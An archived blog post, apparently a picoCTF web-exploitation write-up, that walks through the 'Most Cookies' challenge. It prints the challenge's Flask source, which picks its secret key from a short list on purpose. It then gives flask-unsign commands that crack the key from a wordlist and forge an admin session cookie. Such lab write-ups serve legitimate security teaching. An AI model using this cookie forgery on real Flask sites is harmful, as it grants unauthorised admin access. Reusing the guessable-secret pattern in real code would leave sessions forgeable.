# CTF Day(43)

- **Source URL:** https://medium.com/@ahmednarmer1/ctf-day-43-1a92e694ba8a?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905112804/https://medium.com/@ahmednarmer1/ctf-day-43-1a92e694ba8a
- **Fetched:** 2026-12-20
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10315 (id 10315)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# CTF Day(43)

## picoCTF Web Exploitation: Most Cookies

## Introduction

### Flask Framework

Flask is a lightweight and flexible web framework written in Python. It is designed to make getting started quick and easy, with the ability to scale up to complex applications. Flask follows the *micro-framework* approach, meaning it does not include built-in tools like form validation or database abstraction, giving developers more control and flexibility. It’s commonly used to build APIs, small web applications, and services where simplicity and customization are important.

Key features include:

- Minimal setup and boilerplate
- Built-in development server and debugger
- URL routing
- Support for cookies and sessions
- Extensible with numerous third-party plugins

### **flask-unsign Tool**

`flask-unsign` is a security tool used to analyze and manipulate Flask session cookies. It can:

- Decode session data without the secret
- Brute-force weak secret keys
- Re-sign modified session cookies

## Challenge Walkthrough

```
#Source code
from flask import Flask, render_template, request, url_for, redirect, make_response, flash, session
import random
app = Flask(__name__)
flag_value = open("./flag").read().rstrip()
title = "Most Cookies"
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", "lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
app.secret_key = random.choice(cookie_names)
@app.route("/")
def main():
 if session.get("very_auth"):
  check = session["very_auth"]
  if check == "blank":
   return render_template("index.html", title=title)
  else:
   return make_response(redirect("/display"))
 else:
  resp = make_response(redirect("/"))
  session["very_auth"] = "blank"
  return resp
@app.route("/search", methods=["GET", "POST"])
def search():
 if "name" in request.form and request.form["name"] in cookie_names:
  resp = make_response(redirect("/display"))
  session["very_auth"] = request.form["name"]
  return resp
 else:
  message = "That doesn't appear to be a valid cookie."
  category = "danger"
  flash(message, category)
  resp = make_response(redirect("/"))
  session["very_auth"] = "blank"
  return resp
@app.route("/reset")
def reset():
 resp = make_response(redirect("/"))
 session.pop("very_auth", None)
 return resp
@app.route("/display", methods=["GET"])
def flag():
 if session.get("very_auth"):
  check = session["very_auth"]
  if check == "admin":
   resp = make_response(render_template("flag.html", value=flag_value, title=title))
   return resp
  flash("That is a cookie! Not very special though...", "success")
  return render_template("not-flag.html", title=title, cookie_name=session["very_auth"])
 else:
  resp = make_response(redirect("/"))
  session["very_auth"] = "blank"
  return resp
if __name__ == "__main__":
 app.run()
```
The title and description suggest the lab involves cookie manipulation and Flask encryption. After reviewing the provided source code, here’s a breakdown of the challenge:

1. **Initial Visit**
When you first access the application, it sets the cookie`session["very_auth"] = "blank"` and redirects you to the homepage with a search bar.
2. **Cookie Name Logic**
The source code contains a list of cookie names. If you search for one of these valid names, the server will update your session cookie to`{"very_auth":"<cookie_name>"}`. However, this session is encrypted using a **random secret key** chosen from the cookie name list every time the app runs.
3. **The Goal**
Your objective is to forge a session with`{"very_auth":"admin"}`. To do this:

- Use a tool like `flask-unsign` to **crack the secret key** (since it's weak and from a known list).
- Once cracked, re-sign a new session with `very_auth` set to `"admin"` using that secret.
- Replace your browser’s cookie with the forged one and refresh to get the flag.

So lets start by searching for snickerdoodle

After submitting “snickerdoodle” in the search bar, the backend responded by setting the following session cookie:

eyJ2ZXJ5X2F1dGgiOiJzbmlja2VyZG9vZGxlIn0.aII11A.KI5Gp\_O89SWXNZUOXtpQKdLQxdM

To manipulate this cookie, we first need to understand its structure:

\<base64-encoded payload>.\<timestamp or salt>.\<HMAC signature>

The first part contains the session data ({“very\_auth”:”snickerdoodle”}), while the signature is generated using a secret key to ensure the data hasn’t been tampered with. Our goal is to discover this secret key using a tool like flask-unsign

First thing we will type that command using shell (note Wordlist.txt is a file contains the cookies name)

 `flask-unsign --unsign --cookie 'eyJ2ZXJ5X2F1dGgiOiJzbmlja2VyZG9vZGxlIn0.aII11A.KI5Gp_O89SWXNZUOXtpQKdLQxdM' -w Wordlist.txt`
Now that we’ve discovered the secret key is `peanut butter`, we can forge our own session cookie with the value `{"very_auth":"admin"}` — this should grant us access to the flag.

We’ll use the following command:

```
flask-unsign --sign --cookie '{"very_auth": "admin"}' --secret 'peanut butter'
eyJ2ZXJ5X2F1dGgiOiJhZG1pbiJ9.aII4Fw.AUc5BG_bSK0Qa-Vo1VyI4uDMbRA
```
Now just replace your browser’s session cookie with the new cookie

Then refresh the page — and the flag will appear

## The Point of This Lab

This lab offers a quick insight into the Flask framework and how it handles session cookies.
